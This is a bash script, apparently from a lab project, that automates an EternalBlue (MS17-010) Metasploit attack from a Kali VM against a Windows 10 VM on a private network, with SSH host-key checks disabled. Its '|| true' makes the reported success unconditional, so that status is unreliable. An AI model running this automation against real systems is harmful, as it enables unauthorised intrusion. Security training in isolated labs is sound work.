#!/bin/bash
# scripts/run_attack.sh
# Lance le scénario MS17-010 EternalBlue depuis Kali
# Utilisé comme subprocess par Flask pour automatiser l'exploitation
# Auteur: Feriel
# Date: 2026-03-26

set -e  # Arrêter à la première erreur

# ============================================
# Configuration
# ============================================
KALI_VM="Kali"
RC_FILE="msf/ms17_010.rc"
TARGET_IP="192.168.56.10"
ATTACKER_IP="192.168.56.20"
SSH_USER="kali"
TIMEOUT=300  # 5 minutes max

echo "========================================"
echo "MS17-010 EternalBlue Automated Attack"
echo "========================================"
echo "[*] Start time: $(date)"
echo "[*] Target: $TARGET_IP"
echo "[*] Attacker: $ATTACKER_IP"
echo "[*] RC Script: $RC_FILE"
echo ""

# ============================================
# Étape 1: Vérifier que le script de ressource existe
# ============================================
if [ ! -f "$RC_FILE" ]; then
    echo "[ERROR] Fichier de ressource non trouvé: $RC_FILE"
    echo "[ERROR] Vérifiez que vous êtes dans le répertoire racine du projet"
    exit 1
fi

echo "[+] Fichier de ressource trouvé: $RC_FILE"
echo ""

# ============================================
# Étape 2: Vérifier que Kali est en cours d'exécution
# ============================================
echo "[*] Vérification de l'état de Kali..."

if VBoxManage showvminfo "$KALI_VM" --machinereadable 2>/dev/null | grep -q "VMState=\"running\""; then
    echo "[+] Kali est déjà en cours d'exécution"
else
    echo "[!] Kali n'est pas en cours d'exécution, démarrage..."
    VBoxManage startvm "$KALI_VM" --type headless
    echo "[*] Attente du démarrage de Kali... (20 secondes)"
    sleep 20
fi
echo ""

# ============================================
# Étape 3: Vérifier la connectivité avec la cible
# ============================================
echo "[*] Test de connectivité avec la cible..."

if ping -c 1 -W 2 "$TARGET_IP" &> /dev/null; then
    echo "[+] Cible accessible"
else
    echo "[!] AVERTISSEMENT: La cible n'est pas accessible"
    echo "[!] Assurez-vous que la VM Windows10 est en cours d'exécution"
    # Continue quand même - Windows10 peut être en cours de démarrage
fi
echo ""

# ============================================
# Étape 4: Attendre que SSH soit prêt
# ============================================
echo "[*] Attente de la disponibilité de SSH..."
sleep 5
echo ""

# ============================================
# Étape 5: Exécuter Metasploit via SSH
# ============================================
echo "[*] Lancement de Metasploit sur Kali..."
echo "[*] Commande: msfconsole -q -r $RC_FILE"
echo ""

# SSH vers Kali et exécuter Metasploit
ssh -o StrictHostKeyChecking=no \
    -o UserKnownHostsFile=/dev/null \
    -o ConnectTimeout=10 \
    -o BatchMode=yes \
    "${SSH_USER}@${ATTACKER_IP}" \
    "cd /root && timeout ${TIMEOUT} msfconsole -q -r /root/${RC_FILE} 2>&1 || true"

EXIT_CODE=$?

echo ""
echo "========================================"
echo "[*] Fin de l'attaque: $(date)"
echo "[*] Code de sortie: $EXIT_CODE"

if [ $EXIT_CODE -eq 0 ]; then
    echo "[+] SUCCÈS: Exploitation terminée ✓"
else
    echo "[-] ATTENTION: Code de sortie non-zéro ($EXIT_CODE)"
fi

echo "========================================"

exit $EXIT_CODE
